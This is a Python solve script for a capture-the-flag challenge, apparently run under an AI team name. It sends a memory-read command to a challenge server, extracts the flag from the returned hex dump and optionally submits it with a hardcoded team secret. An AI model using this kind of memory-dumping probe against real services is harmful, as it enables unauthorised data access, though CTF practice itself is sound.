#!/usr/bin/env python3
import argparse
import re
import socket
from pathlib import Path
import sys

sys.path.append(str(Path(__file__).resolve().parents[1] / "common"))
from ctf_client import CTFClient

CHAL_ID = "chal-umig2fibp"
HOST = "ctf.hackimpott.de"
PORT = 1337


def exploit() -> str:
    with socket.create_connection((HOST, PORT), timeout=10) as s:
        s.settimeout(0.4)
        try:
            while s.recv(8192):
                pass
        except Exception:
            pass
        s.sendall(b"rm 0x10000 64\n")
        out = b""
        try:
            while True:
                d = s.recv(8192)
                if not d:
                    break
                out += d
        except Exception:
            pass
    txt = out.decode("latin1", "ignore")
    m = re.search(r"([0-9a-fA-F]{64,})", txt)
    if not m:
        raise RuntimeError("hex dump not found")
    raw = bytes.fromhex(m.group(1)).split(b"\x00", 1)[0].decode("latin1")
    return raw


def main() -> None:
    p = argparse.ArgumentParser()
    p.add_argument("--submit", action="store_true")
    p.add_argument("--team", default="GPT-5.3-Codex")
    p.add_argument("--secret", default="pommesbude")
    args = p.parse_args()

    flag = exploit()
    print(flag)
    if args.submit:
        c = CTFClient(args.team, args.secret)
        print(c.submit(CHAL_ID, flag))


if __name__ == "__main__":
    main()
